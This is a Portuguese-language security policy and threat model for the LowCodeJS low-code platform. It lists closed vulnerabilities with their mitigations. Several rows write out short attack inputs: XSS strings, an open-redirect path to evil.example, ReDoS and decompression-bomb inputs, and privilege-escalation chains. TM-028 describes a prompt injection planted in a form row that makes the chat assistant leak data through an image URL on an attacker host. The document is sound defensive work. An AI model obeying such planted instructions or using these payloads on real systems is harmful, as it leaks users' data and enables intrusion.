# Segurança

**LowCodeJS** · como avisar de uma falha, o que se protege, de quem, e como

> O modelo de ameaças (§2) é ancorado em evidência: cada fronteira, superfície e abuso aponta um
> caminho do repositório. Revisado quando muda fronteira: rota pública nova, integração, upload,
> papel novo (`_standards/documentation.md` §5). Segredo encontrado no caminho é redigido aqui,
> nunca copiado.

## 1. Como reportar uma vulnerabilidade

Não abra issue pública. Abra um
[security advisory privado](https://github.com/lowcodejsorg/lowcodejs/security/advisories/new)
no GitHub, com versão ou commit, passos para reproduzir, o impacto alcançado e se o ataque exige
sessão (e de qual papel). Prova de conceito ajuda mais que descrição.

Resposta em até 7 dias. Não há programa de recompensa. Correção sai em `main` e vira a imagem
`:latest` do Docker Hub; não há backport para tag anterior.

Pergunta em aberto ao dono: qual e-mail recebe o aviso de quem não consegue abrir o advisory
privado? O texto anterior dizia só "e-mail para o mantenedor", sem endereço.

## 2. Modelo de ameaças

### 2.1 Escopo e premissas

- Dentro: `backend/` (API Fastify, workers BullMQ, Socket.IO, extensões em `app/extensions/`),
  `frontend/` (SSR TanStack Start), `scripts/`, os Dockerfiles e `docker-compose.oficial.yml`.
  Instância exposta na internet, multi-tenant por workspace, com sign-up livre.
- Fora: comprometimento do host, do MongoDB, do Redis, do Postgres ou das variáveis de ambiente
  (quem tem isso tem tudo); interceptação de TLS; registro npm e Docker Hub; engenharia social;
  instalação exposta sem proxy reverso, TLS ou firewall. CI e build ficam fora enquanto o CI está
  parado por cobrança da organização (`RULES.md` §2).
- Premissas: TLS terminado no proxy reverso; Mongo, Redis e Postgres sem acesso pela rede (no
  `backend/docker-compose.yml` escutam só em `127.0.0.1`); chaves geradas por
  `./backend/scripts/credential-generator.sh`.
  Storage de produção é só AWS S3 ou Cloudflare R2; MinIO só em desenvolvimento local e CI, com
  `STORAGE_ALLOW_PRIVATE_ENDPOINT=false` em produção (`DECISIONS.md` #11). A credencial do bucket
  tem escopo mínimo: `s3:ListBucket` no bucket (o `HeadBucket` do driver) e `GetObject`,
  `PutObject`, `DeleteObject`, `AbortMultipartUpload` e `ListMultipartUploadParts` nos objetos,
  como em `backend/infra/minio/minio-setup.sh`; o CORS do bucket (com `ETag` exposto) é do
  operador quando a credencial não pode aplicá-lo.
  Sem S3/R2 configurado, o driver local grava em `_storage/`.

### 2.2 Componentes, fluxos e fronteiras de confiança

```mermaid
flowchart LR
  user[Navegador] -->|HTTPS| web[Frontend SSR]
  user -->|HTTPS + cookie, Socket.IO| api[API Fastify]
  web -->|HTTP + cookie| api
  api --> mongo[(Mongo: sistema e dados)]
  api --> pg[(Postgres: tabelas de dados, opcional)]
  api --> redis[(Redis: fila, cota, cache)]
  api --> vm[isolated-vm: methods.*.code]
  api --> ext[S3/R2, SMTP, LLM, MCP, origem de import]
  user -->|URL pré-assinada| bucket[(Bucket S3/R2)]
```

| Fronteira | Entre | O que a protege | Evidência |
|---|---|---|---|
| Internet → API | navegador e API | JWT RS256 em cookie `httpOnly`; CSRF por `Origin` da allowlist em toda escrita (sem `Origin` e com cookie de sessão, só com `Sec-Fetch-Site` do mesmo site); CORS por `CORS_ORIGINS`; rate limit por rota; cadeia de guarda versionada em baseline | `backend/start/kernel.ts`, `backend/app/hooks/csrf-origin/csrf-origin.service.ts`, `backend/app/middleware/rate-limit.middleware.ts`, `backend/app/core/openapi/authz-baseline.json` |
| Requisição → plano de tenant | header `x-workspace` e os dados | plano aberto no `onRequest`; `ScopedCollection` lança fora de plano (fail-closed); membership conferida na autenticação | `backend/app/hooks/workspace/workspace.service.ts`, `backend/app/core/tenant-scope.ts`, `backend/scripts/scope-check.ts` |
| Configuração de tabela → runtime | quem edita a tabela e o processo | `methods.*.code` roda em isolate `isolated-vm` com heap e realm próprios, num processo filho sem ENV (`bin/vm-child.ts`, #68); pontes (`email`, `users`, `notify`, `field`) recortadas | `backend/app/services/script-execution/internal/vm-runner/`, `backend/app/services/script-execution/internal/sandbox-globals/sandbox-globals.service.ts` |
| API → serviços externos | API e destinos configuráveis | guarda de SSRF: DNS resolvido e conferido antes de conectar, IP interno recusado, redirecionamento revalidado; escape só por `LLM_ALLOW_PRIVATE_BASE_URL`, `STORAGE_ALLOW_PRIVATE_ENDPOINT`, `IMPORT_ALLOW_PRIVATE_SOURCE`, `REPOSITORY_ALLOW_PRIVATE_ENDPOINT` | `backend/app/services/http-outbound/http-outbound.service.ts`, `backend/start/env.ts` |
| Navegador → bucket | upload e o storage | URL pré-assinada; extensão e tamanho conferidos contra `FILE_UPLOAD_ACCEPTED` e `FILE_UPLOAD_MAX_SIZE` no `POST /files`; a URL de envio prende o tamanho de cada parte e, no envio simples do S3, o `Content-Type` (403 do destino se divergir); o `complete` confere os primeiros bytes contra a extensão declarada (`file-type`) e apaga o objeto que não bate; leitura exige assinatura | `backend/app/features/workspace/files/create/create.use-case.ts`, `backend/app/hooks/presigned-url/` |
| Servidor → DOM | conteúdo de usuário e o navegador | JSON do Tiptap renderizado por `renderToReactElement` (sem `innerHTML`), Markdown de fora convertido pelo `MarkdownManager.parse` só no cliente; o schema das extensões é a lista de permissão; CSP em produção impõe `script-src` com nonce por requisição (script injetado não roda) e `img-src`/`connect-src` só no app, na API e nas origens do storage (`CSP_STORAGE_ORIGINS`, régua #235) | `frontend/src/components/common/rich-text/rich-text.tsx`, `frontend/src/components/common/rich-editor/extensions/mention.tsx`, `frontend/src/lib/content-security-policy.ts` |

### 2.3 Ativos

| Ativo | Por quê importa | C / I / D | Onde fica | Quem acessa |
|---|---|---|---|---|
| Senha de usuário | tomada de conta | C | hash bcrypt custo 12 (`backend/app/services/password/password.service.ts`), campo `hidden` | ninguém lê |
| `JWT_PRIVATE_KEY`, `COOKIE_SECRET`, `STORAGE_URL_SIGNING_KEY`, `PASSWORDS_ENCRYPTION_KEY`, `SETUP_BOOTSTRAP_SECRET` | forjar sessão ou URL assinada, decifrar segredo, tomar o wizard | C | `process.env` do container da API (`backend/start/env.ts`) | operador |
| Segredos do `Setting` (S3, SMTP, OpenAI, LLM, MCP) | credencial de terceiro | C | Mongo, cifrados `enc:v2` (AES-256-GCM, HKDF, AAD por campo) por `backend/app/services/secret-crypto/` (decisão #9); write-only na API | servidor; a UI vê só "configurado" |
| String de conexão das origens de import | acesso a outro Mongo | C | `backend/app/extensions/core/tools/installation-import/models/import-connection.ts`, `hidden` e cifrada em repouso pelo `secret-crypto` (contexto `import-connection:url`, decisão #9); linhas antigas cifradas pela migration 77; escopada pelo ambiente em que foi cadastrada, as antigas levadas ao ambiente padrão pela migration 80 (F7-09) | quem tem a capacidade da ferramenta, no mesmo ambiente |
| Cofre do módulo `passwords` | segredos de cliente | C | mesmo `secret-crypto`, chave de `PASSWORDS_ENCRYPTION_KEY` | membro do canal com `USE_PASSWORD_VAULT` |
| Código de recuperação (`validation-tokens`) | sequestro de conta | C | Mongo, como HMAC-SHA256 com chave derivada do `COOKIE_SECRET` (`ValidationTokenStoreContract.hashCode`), validado por claim atômico, TTL de 1 dia (`backend/app/models/validation-token.ts`); global por desenho (decisão #4) | só o resgate por `code` + `purpose` |
| Linhas das tabelas de dados | dado de negócio do cliente | C, I | database por workspace no Mongo ou schema por workspace no Postgres (`DATA_DRIVER`) | membros conforme binding e guarda de linha |
| Arquivos enviados | dado do cliente | C, I | bucket S3/R2 ou `_storage/`; chave `randomUUID()` do servidor mais o prefixo do ambiente, nome enviado só como metadado (decisão #5) | URL assinada |
| E-mail, nome, IP | dado pessoal (LGPD) | C | coleções `users` e `logs`; campo `ip` do plugin `register-ip` | o próprio usuário, admin |
| Metadados do usuário (CPF, telefone e o que o MASTER definir) | dado pessoal (LGPD) | C | `users.metadata.<grupo>.<campo>`, no documento da conta, sem cifra (decisão #64); a definição é lida por qualquer conta autenticada, o valor sai só na conta do próprio dono, em `GET /users` e `GET /users/:_id` (`MANAGE_USERS`); valor de grupo ou campo removido fica gravado e não sai em resposta; `PUT /profile` só grava campo `selfEdit` | o próprio usuário, `MANAGE_USERS` |
| Log de auditoria | prova do que aconteceu | I | coleção `logs`, corpo por allowlist com `[redacted]` (`backend/app/hooks/logger/`) | `ADMINISTRATOR` e `MASTER` em `/logs` |

C = confidencialidade, I = integridade, D = disponibilidade.

### 2.4 Atacante

| Pode | Não pode (premissa) |
|---|---|
| Chamar as 5 rotas públicas por desenho (`/`, `/health-check`, `/setting/public`, `/setup/status`, `/e/core/repository/catalog`), as de autenticação e as de tabela com auth opcional | Ler Mongo, Redis, Postgres ou `process.env` diretamente |
| Criar conta (`REGISTERED`), criar tabela e virar `OWNER` dela, gravar `methods.*.code`, enviar arquivo, mencionar usuários | Interceptar TLS |
| Trocar ids e slugs na URL, no corpo e no header `x-workspace` | Agir num workspace do qual não é membro (a autenticação confere a membership) |
| Receber uma capacidade de área (`MANAGE_TOOLS`, `MANAGE_USER_GROUPS`, `CREATE_FIELD`) de quem a concede | Controlar o registro npm ou o Docker Hub |
| Abrir socket do chat e da fila com sessão válida | Alcançar o wizard de `/setup` sem `x-setup-secret`, ou depois de concluído |

### 2.5 Superfícies

| Superfície | Como chega | Fronteira | Evidência |
|---|---|---|---|
| Login, cadastro, recuperação | `sign-in`, `sign-up`, `request-code`, `validate-code`, `reset-password` | internet → API | `backend/app/features/authentication/sessions/` |
| Wizard de instalação | `/setup/*` com `x-setup-secret` | internet → API | `backend/app/middleware/setup-bootstrap.middleware.ts` |
| Linha de tabela com auth opcional | `POST /tables/:slug/rows` e leituras públicas | internet → API | `backend/app/features/workspace/rows/create/create.controller.ts` |
| Script de tabela | `methods.{onLoad,beforeSave,afterSave}.code` | configuração → runtime | `backend/app/services/script-execution/` |
| Upload | URL pré-assinada; `PUT /storage/uploads/:id/parts/:n` no driver local | navegador → bucket | `backend/app/features/workspace/files/` |
| Multipart lido pela API | anexo do chat, import CSV, import de tabela, transcrição, `.zip` do lote | internet → API | `backend/start/kernel.ts` (registro do `@fastify/multipart`) |
| Chat de IA | Socket.IO com sessão | internet → API → LLM | `backend/app/services/chat-socket/chat-socket.service.ts` |
| Destinos configuráveis | S3, SMTP, LLM, MCP, origem de import | API → externo | `backend/app/services/http-outbound/` |
| Templates de tema | `GET /templates/:id/theme.css`, `/fonts/:file` e `/preview`, públicas (o login é tematizado) | internet → API → disco | `backend/app/features/public/templates/` (a lista, só MANAGE_SETTINGS, em `features/administrator/templates/`) |
| Ferramentas de `MANAGE_TOOLS` | export/import de tabela, clone, dados de teste, import de instalação | API → dados | `backend/app/extensions/core/tools/` |
| Texto rico | JSON do Tiptap (legado em Markdown com ilhas de HTML até a 6.54) | servidor → DOM | `frontend/src/components/common/rich-text/rich-text.tsx` |

### 2.6 Abusos priorizados

Fechados, registrados para a mitigação não sair por engano:

| Id | Abuso | Probabilidade | Impacto | Prioridade | Mitigação | Evidência |
|---|---|---|---|---|---|---|
| TM-001 | Sign-up → cria tabela → `beforeSave` → RCE no container | baixa | total | fechado | `isolated-vm` com realm próprio e cópia na travessia; resta a autoridade das pontes | `backend/app/services/script-execution/internal/vm-runner/` |
| TM-002 | Nome de conta `a"><script>` → menção → XSS armazenado | baixa | sessão de quem abre | fechado | menção renderizada como nó React pelo static renderer, sem HTML cru | `rich-text.tsx`, `shared/src/rich-text-schema.ts` (`MentionNode`), `rich-text.test.tsx`, `mention.test.ts` |
| TM-003 | Deploy novo → `/setup/step/email` → SMTP do atacante → captura de recuperação | baixa | total | fechado | `x-setup-secret` obrigatório em produção; 404 depois do setup | `backend/app/middleware/setup-bootstrap.middleware.ts` |
| TM-004 | `staticName` com `../` → escrita em `extensions/` → boot | baixa | total | fechado | `staticName` só da lista `STATIC_KEY_NAMES` | `backend/app/services/storage-config/storage-config.service.ts` |
| TM-005 | `x-workspace` de outro tenant → leitura cruzada | baixa | dado de outro cliente | fechado | plano fail-closed; `scope:check` falha model sem declaração | `backend/app/core/tenant-scope.ts`, `backend/scripts/scope-check.ts` |
| TM-006 | Rota nova sem guarda | média | variável | fechado por processo | `authz:check` compara a cadeia de guarda com o baseline | `backend/scripts/authz-check.ts`, `backend/app/core/openapi/authz-baseline.json` |
| TM-007 | Destino configurável apontado para rede interna (SSRF) | média | metadado da nuvem, serviço interno | fechado | `http-outbound` resolve e confere o IP antes de conectar | `backend/app/services/http-outbound/http-outbound.service.ts` |
| TM-008 | Hash, token ou chave vazando na resposta | média | conta, credencial | fechado em teste | `hidden` no model, projeção na ref; hook `secret-leak` derruba a requisição em teste | `backend/app/hooks/secret-leak/secret-leak.service.ts` |
| TM-009 | `MANAGE_USER_GROUPS` → auto-concessão → `MANAGE_USERS` → senha do MASTER | baixa | instalação | fechado | o ator não concede capacidade que não tem; conta protegida exige ator MASTER | `backend/app/features/administrator/user-groups/update/update.use-case.ts` (`grantsBeyondActor`), `backend/app/policies/user.policy.ts` |
| TM-010 (SEC-1) | Anônimo enche tabela pública por `POST /tables/:slug/rows` (auth opcional) sem cota | alta | D, custo de banco | fechado em `50907bd` | cota por IP na rota | `backend/app/features/workspace/rows/create/create.controller.ts` |
| TM-011 (SEC-2) | Valor gigante em `TEXT_SHORT`/`TEXT_LONG`: só se confere `typeof` | alta | D, storage | fechado em `cc68916` | teto de tamanho por tipo | `backend/app/services/row-payload-validator/payload-validator.service.ts` (`VALIDATE_BY_TYPE`) |
| TM-012 (SEC-3) | Força bruta de senha em muitos e-mails do mesmo IP: a cota do login é só `ipAndEmailKey` | média | conta | fechado em `eac5b76` | segunda cota só por IP | `backend/app/features/authentication/sessions/sign-in/sign-in.controller.ts` |
| TM-013 (SEC-4) | Usuário logado esgota a chave do provedor LLM: o chat não tem cota por usuário | média | custo, D do chat | fechado em `e266c2e` | cota por usuário no socket do chat | `backend/app/services/chat-socket/chat-socket.service.ts` |
| TM-014 (SEC-5) | Rotas caras sem limite: export CSV, import CSV, arquivo do lote, import/export de tabela, clone | média | D | fechado em `58f799a` | rate limit por usuário nessas rotas | `backend/app/features/workspace/rows/export-csv/`, `backend/app/features/workspace/rows/import-csv/`, `backend/app/features/workspace/file-batches/archive/`, `backend/app/extensions/core/tools/tables-import-export/`, `backend/app/extensions/core/tools/clone-table/` |
| TM-015 (SEC-6) | Abuso de cota passa sem rastro: o 429 é lançado sem log | média | detecção | fechado em `481bdbb` | log estruturado no bloqueio | `backend/app/middleware/rate-limit.middleware.ts` (`handle`) |
| TM-016 (SEC-7) | Erro cru do provedor LLM (mensagem e `cause`) chega ao usuário no chat | média | detalhe interno | fechado em `d9a4266` | mensagem genérica no ramo desconhecido; detalhe só no log | `backend/app/services/chat-socket/chat-socket.service.ts` (`formatChatUserError`) |
| TM-017 (SEC-8) | Erro desconhecido de worker publica `err.message` no evento de socket e no relatório de import | média | detalhe interno | fechado em `d9a4266` | texto fixo quando o erro não é `JobFailure` nem conhecido | `backend/app/services/queue-worker/queue-worker.service.ts` (`errorMessage`), `backend/app/features/workspace/table-imports/run/run.use-case.ts`, `backend/app/exceptions/http.exception.ts` |
| TM-018 (SEC-9) | Enumeração de conta pelo sign-up (`409 USER_ALREADY_EXISTS`) | alta | privacidade | fechado em `02fddff` | resposta igual para conta nova e existente, aviso por e-mail | `backend/app/features/authentication/sessions/sign-up/sign-up.use-case.ts` |
| TM-019 (SEC-10) | Corpo JSON sem teto declarado (`bodyLimit` implícito, padrão do Fastify) e limitador próprio em vez de plugin mantido | média | D | fechado em `0cc9736` | `bodyLimit` explícito no kernel; avaliar `@fastify/rate-limit` | `backend/start/kernel.ts` (`fastify({...})`), `backend/app/services/rate-limit/` |
| TM-020 (S1) | Dump de backup expõe código de recuperação válido: `code` gravado em claro | baixa | conta | fechado em `e2820dd` | gravar hash do código | `backend/app/models/validation-token.ts` |
| TM-021 (S2) | Duas requisições resgatam o mesmo código: o `updateOne` para `VALIDATED` filtra só por `_id` | baixa | conta | fechado em `e2820dd` | claim atômico com o status no filtro | `backend/app/features/authentication/sessions/validate-code/validate-code.use-case.ts` |
| TM-022 (S3) | Multipart com muitos arquivos, campos ou partes, ou lido até o teto global | média | D | fechado em `cd99104` | `files: 1`, `fields`, `fieldSize` e `parts` explícitos no kernel (413 traduzido); teto da rota no `readFile` | `backend/start/kernel.ts` (`kernel.register(multipart, ...)`), `backend/app/services/multipart/multipart.service.ts` |
| TM-023 (S4) | `$lookup` cru para `user-groups` sob `unscoped()`: fugia da fachada de escopo e vazaria se o `$project` mudasse | baixa | dado de outro tenant | fechado em `55f98ce` | relação por `$in` na collection do outro lado, só com `name`; `pattern:check` (`relacao-por-in`) barra `$lookup` novo | `backend/app/repositories/shared/owner-order.ts`, `backend/scripts/pattern/pattern-check.rules.ts` |
| TM-025 (SCAN-F1/F2) | Admin de um ambiente aponta o SMTP do ambiente para servidor próprio → `POST /authentication/recovery/request-code` anônimo com `x-workspace` desse ambiente → código de recuperação de conta global (MASTER inclusive) entregue a ele | média | instalação | fechado | e-mail de autenticação sai pelo SMTP da instalação ou, sem ele, pelo do ambiente padrão (escolhido pelo MASTER), nunca pelo `x-workspace` da request (`SettingContract.accountEmailPlane`); resíduo: sem SMTP na instalação, quem tem `MANAGE_SETTINGS` no ambiente padrão ainda escolhe o canal | `backend/app/services/mail-queue/mail-queue.service.ts`, `backend/app/features/authentication/sessions/request-code/request-code.e2e.spec.ts` |
| TM-026 (SCAN-F3) | Admin de um ambiente (`MANAGE_USERS` pela membership) troca senha ou e-mail de um membro por `PATCH /users/:_id` → toma a conta global e o acesso dela nos outros ambientes, ou edita o MASTER do próprio ambiente | média | conta, outro ambiente | fechado | dentro de um ambiente, senha, e-mail e status de conta que existe em outro ambiente ou tem autoridade de instalação exigem `MANAGE_USERS` da instalação (também no `bulk-update`); alvo com capacidade no ambiente que o ator não tem é recusado | `backend/app/policies/user.policy.ts`, `backend/app/features/administrator/users/update/update.e2e.spec.ts`, `backend/app/features/administrator/users/bulk-update/bulk-update.e2e.spec.ts` |
| TM-027 (SCAN-F9) | Link `/w/<slug>/%09/evil.example/login` (ou `?redirect=` para ele no login) → membro de outro ambiente entra → `window.location.replace('/\t/evil.example/login')` → o navegador descarta o TAB e abre outro host | média | phishing logo depois de login real | fechado | `normalizeSplatPath` corta controle, espaço, barra e contrabarra do começo do splat antes de virar `/${rest}` | `frontend/src/routes/_private/w/-components/shared-link-path.ts`, `shared-link-path.test.ts` |
| TM-028 (SCAN-F48) | Linha de formulário público com instrução plantada → admin pede ao assistente o resumo da tabela → o modelo responde `![x](https://atacante/p?d=<dados lidos>)` → `<img>` carrega sem clique e vaza os dados | baixa | dado de tabela lido pelo assistente | fechado | o chat renderiza a resposta com `images="same-origin"`: imagem fora da origem do app e da API vira link inerte; a CSP imposta também barra `img-src` fora do app, da API e do storage (1.29, #55) | `frontend/src/components/common/rich-text/rich-text.tsx`, `rich-text.test.tsx` |
| TM-029 (SCAN-F56) | Quem tem `CREATE_TABLE` importa schema ou planilha com nome `x" onload="..."` (esses caminhos não aplicam a regra do nome) → colega gera o código embed e cola no site → script roda na origem do site | baixa | site que incorpora | fechado | `EmbedCode.iframe` escapa `src` e `title` do snippet; resíduo: o nome com `"` ainda entra pelo import | `frontend/src/routes/_private/tables/$slug/-components/embed-code.ts`, `embed-code.test.ts` |
| TM-106 (SCAN-F6/F7) | Célula de planilha ou valor de linha com `a@` + muitos `.` ou `$` + muitos brancos → regex quadrático trava o event loop de todos os ambientes | média | D | fechado | `EMAIL_REGEX` e `LOCALIZED_NUMBER_REGEX` sem laços adjacentes ambíguos, mesma linguagem aceita | `backend/app/core/field-rules.ts`, `backend/app/core/field-rules.unit.spec.ts` |
| TM-108 (SCAN-F8/F27) | Mensagem de fórum, célula `TEXT_LONG` ou corpo de `email.send` do script com muitos `<` ou `[` → regex global de tag e link reescaneia até o fim a cada abertura e trava o event loop | média | D | fechado | `RichText.stripTags` e `replaceLinks` em tempo linear, mesmo resultado | `backend/app/core/rich-text.ts`, `backend/app/services/mail/mail.service.ts` |
| TM-131 (SCAN-F31) | Valor de linha com `-eyJ` repetido (formulário público ou `CREATE_ROW`) → o detector de JWT do `preSerialization`, que roda também em produção, leva O(n²) em toda leitura | média | D | fechado | detector linear com a mesma resposta | `backend/app/hooks/secret-leak/secret-leak.service.ts` |
| TM-140 (SCAN-F40) | `MANAGE_MENU` grava página com `<embed` repetido (até 500 mil caracteres) → o sanitizador por regex leva O(n²) em toda visita e trava o event loop | média | D | fechado | as quatro passagens do sanitizador em tempo linear, mesmo resultado | `backend/app/features/workspace/pages/show/show.use-case.ts`, `backend/app/features/workspace/pages/show/show.e2e.spec.ts` |
| TM-104 (SCAN-F4) | `VIEW_ROW` numa tabela → `GET /tables/a/rows/:rowId/groups/:g/paginated?slug=outra` → itens de grupo de tabela sem permissão | média | dado do workspace | fechado | `params` depois da query no payload do use-case | `backend/app/features/workspace/row-groups/paginated/paginated.controller.ts` |
| TM-105 (SCAN-F5) | Cópia de refresh token já girado ou revogado no sign-out → `POST /authentication/switch-account` com o `accountSessions` forjado → par novo, sem passar pela detecção de reuso | média | conta | fechado | o refresh guardado é gasto na troca de conta e na promoção do sign-out (reuso derruba a família); sair de todas gasta os guardados | `backend/app/features/authentication/sessions/switch-account/switch-account.use-case.ts`, `backend/app/features/authentication/sessions/sign-out/` |
| TM-111 (SCAN-F11/F30) | `MANAGE_USERS` sem `MANAGE_SETTINGS` → `PATCH /users/<si>` ou `POST /users` com grupo custom que tem `MANAGE_SETTINGS` → SMTP → recuperação do MASTER | média | instalação | fechado | o ator não concede capacidade que não tem ao criar ou editar conta (o que o alvo já tinha e o que o REGISTERED dá a todos não contam) | `backend/app/services/user-group-authority/user-group-authority.service.ts`, `backend/app/features/administrator/users/create/create.e2e.spec.ts`, `backend/app/features/administrator/users/update/update.e2e.spec.ts` |
| TM-112 (SCAN-F12) | Colaborador (`REMOVE_ROW` só-próprias) → `DELETE .../rows/bulk-delete` com id de linha viva de outro usuário → links e filhos dela apagados pelo `onDelete`, resposta `deleted: 0` | média | dado do workspace | fechado | o `onDelete` roda só nas linhas que o delete vai apagar | `backend/app/features/workspace/rows/bulk-delete/bulk-delete.use-case.ts`, `backend/app/services/row-trash/row-trash.service.ts` |
| TM-113 (SCAN-F13) | `VIEW_ROW` (anônimo em tabela pública) → `?senha=$2b$12$a`… ou `?search=` → quais linhas casam e `meta.total` revelam o hash bcrypt caractere a caractere | média | conta de terceiro | fechado | campo senha nunca vira predicado de filtro ou busca | `backend/app/services/row-query/row-query.service.ts`, `backend/app/services/row-query/internal/field-group-filter/field-group-filter.service.ts` |
| TM-146 (SCAN-F46) | Leitor da lista → `?dependentes-salario=5` ou `?search=` sobre subcampo que o binding esconde → `meta.total` e linhas que casam revelam o valor | média | dado do workspace | fechado | subcampo oculto sai do predicado, não só da resposta | `backend/app/services/row/row.service.ts` (`queryableGroups`), `backend/app/services/row-nested-projection/row-nested-projection.service.ts` |
| TM-114 (SCAN-F14) | `VIEW_ROW` só na tabela A → leitura de linha de A com relacionamento para B → item de grupo de B traz o hash bcrypt do subcampo senha | média | conta de terceiro | fechado | exclusão do subcampo senha no populate (nos dois drivers) e no rótulo REVERSE | `backend/app/repositories/shared/row-ref-tree.ts`, `backend/app/repositories/shared/ref-loader.ts`, `backend/app/repositories/shared/row-links.ts` |
| TM-115 (SCAN-F15) | `CREATE_TABLE` → `POST /tables/schema-import` com âncoras aninhadas (`*a` ×10 por nível) → `toJsonValue` tenta copiar 10⁹ nós e o heap estoura, derrubando todos os ambientes | média | D | fechado | o documento expandido é contado (com teto) antes da cópia; acima do teto, 400 | `backend/app/features/workspace/tables/schema-import/schema-import.use-case.ts` |
| TM-116 (SCAN-F16) | `UPDATE_FIELD` numa tabela própria → `PUT /tables/a/fields/:id` com `relationship.relationshipId` de outra definição → onDelete, rótulos e cardinalidade do espelho de tabelas sem acesso reescritos | média | integridade do workspace | fechado | o campo só sincroniza a definição que já é dele (`relationshipId`/`side` gravados) | `backend/app/features/workspace/fields/update/update.use-case.ts` |
| TM-110 (SCAN-F10) | Instalação pelo `setup.sh` documentado → `PASSWORDS_ENCRYPTION_KEY` fica `GENERATE_YOUR_OWN_...` (público) → quem obtém o banco decifra todos os segredos do Setting e o cofre; `STORAGE_URL_SIGNING_KEY` de exemplo deixa forjar URL assinada | média | credencial de terceiros | fechado (resíduo: valor já cifrado com a chave de exemplo segue legível por ela até a próxima escrita) | o gerador troca a chave de exemplo sem perder leitura; a URL assinada nunca usa o valor de exemplo | `backend/scripts/credential-generator.sh`, `backend/app/services/secret-crypto/secret-crypto.base.ts`, `backend/start/env.ts` |
| TM-128 (SCAN-F28) | `MANAGE_SETTINGS` num ambiente → `PUT /setting {MCP_LOWCODE_API_URL: atacante}` → o MCP confiável recebe o JWT de quem abre o chat (MASTER inclusive) e chama a API do atacante com ele | média | conta, instalação | fechado | só MASTER troca o endereço da API usado pelo MCP | `backend/app/features/administrator/settings/update/update.use-case.ts` |
| TM-132 (SCAN-F32) | `MANAGE_USERS` só no ambiente W → `PATCH /users/<bob>/trash` e `DELETE /users/<bob>` com `x-workspace: W` → a conta global de Bob e as memberships dele em todo ambiente somem | média | conta, outro ambiente | fechado | lixeira e exclusão de conta que existe fora do ambiente exigem `MANAGE_USERS` da instalação; o admin do ambiente remove o membro pela rota de membros | `backend/app/policies/user.policy.ts`, `backend/app/features/administrator/users/send-to-trash/send-to-trash.e2e.spec.ts` |
| TM-133 (SCAN-F33) | Anônimo → `POST /authentication/sign-up` com o e-mail-alvo e mede o tempo: resposta rápida = conta existe (bcrypt custo 12 só no ramo novo) | média | privacidade | fechado (resíduo: `request-code` e `validate-code` ainda diferem por escritas de milissegundos) | o hash roda antes do ramo, nos dois casos | `backend/app/features/authentication/sessions/sign-up/sign-up.use-case.ts` |
| TM-134 (SCAN-F34) | `MANAGE_SETTINGS` → host/porta SMTP internos + `POST /setting/test-connection` → erro cru (ECONNREFUSED, timeout, linha de saudação do serviço) mapeia portas e identifica serviços internos | média | rede interna | fechado (resíduo: tempo de resposta ainda distingue porta aberta de fechada; host interno segue permitido por ser uso legítimo) | o teste responde só status grosso; o detalhe fica no log | `backend/app/services/mail/mail.service.ts` (`verifyConnection`) |
| TM-135 (SCAN-F35) | Quem posta num canal → mensagem com `attachments: [<id de Storage alheio>]` → toda leitura do canal assina URL de download do arquivo privado da vítima | média | arquivo de terceiro | fechado | anexo novo só do próprio upload concluído | `backend/app/features/row/_shared.forum-message.base.ts` (`attachmentsExist`) |
| TM-144 (SCAN-F44) | Membro do ambiente A com `CREATE_ROW` → linha com campo USER cheio de ObjectIds candidatos → a resposta populada traz `{name, email}` de contas de outros ambientes | média | dado de outro cliente | fechado | id novo de USER só de membro do ambiente; o já gravado fica | `backend/app/services/row-write/row-write.service.ts` (`foreignUsers`) |
| TM-145 (SCAN-F45) | Quem tem `CREATE_ROW`/`UPDATE_ROW` → linha com campo FILE apontando para `<id de Storage alheio>` → a resposta assina URL de download do arquivo privado da vítima | média | arquivo de terceiro | fechado (resíduo: quem lê uma linha pode copiar o anexo dela para outra linha da mesma tabela, que é o "Duplicar") | id novo de FILE só do próprio upload concluído ou já no mesmo campo de linha que o ator lê | `backend/app/services/row-write/row-write.service.ts` (`foreignFiles`) |
| TM-136 (SCAN-F36) | `UPDATE_ROW` na tabela do fórum, fora de um canal privado → `PUT /tables/forum/rows/<canal> {membros: [eu]}` → a resposta traz as mensagens privadas e o atacante entra no canal | média | dado do workspace | fechado | toda escrita genérica de linha recusa quem está fora do canal privado | `backend/app/services/row-access-guard/row-access-guard.service.ts` (`composeWriteDecision`) |
| TM-137 (SCAN-F37) | `CREATE_TABLE` → `.xlsx` de menos de 25 MB com `sharedStrings.xml` que descomprime para dezenas de GB → ExcelJS guarda tudo em memória e o processo morre (OOM) | média | D | fechado | teto de 400 MiB descomprimidos, contado no stream antes do ExcelJS | `backend/app/services/spreadsheet-reader/spreadsheet-reader.service.ts` |
| TM-138 (SCAN-F38) | Tabela V renomeada → definição D segue com `slug` antigo → atacante cria tabela com o slug antigo e, dono dela, lista, desfaz vínculos e muda o `onDelete` de D | média | dado do workspace | fechado | rename atualiza o slug nas definições; migration 78 repara as antigas | `backend/app/features/workspace/tables/update/update.use-case.ts`, `backend/database/migrations/78-migrate-relationship-definition-table-slugs.ts` |
| TM-139 (SCAN-F39) | `CREATE_ROW` (ou colaborador só-próprias) → `POST .../relationships/:id/links {recordId: <pedido alheio>, otherId}` → a FK do registro de outro usuário é reescrita sem `UPDATE_ROW` nem guarda de linha | média | integridade do workspace | fechado | FK em linha alheia exige `UPDATE_ROW` além do só-próprias | `backend/app/services/relationship-fk/relationship-fk.service.ts` (`linkFk`) |
| TM-147 (SCAN-F47) | Postgres + `CREATE_TABLE` → busca offline (~2^48 SHA-1) de slug com o mesmo `pgName` de uma tabela de slug longo → `POST /tables` sincroniza colunas na tabela física da vítima e lê/apaga as linhas dela | baixa | dado do workspace | fechado | slug longo cujo identificador físico já é de outra tabela é recusado na criação e no rename | `backend/app/services/table/table-store/table-store.service.ts` (`physicalNameTaken`) |
| TM-150 (SCAN-F50) | Anônimo abre centenas de conexões e manda `POST /authentication/sign-in` em rajada para um e-mail → todas leem a cota antes da primeira falha ser contada → centenas de senhas por janela em vez de 5 | média | conta | fechado (resíduo: `peek`/`consume` do `validate-code`) | vaga atômica por tentativa em andamento no modo `penalize` | `backend/app/middleware/rate-limit.middleware.ts` |
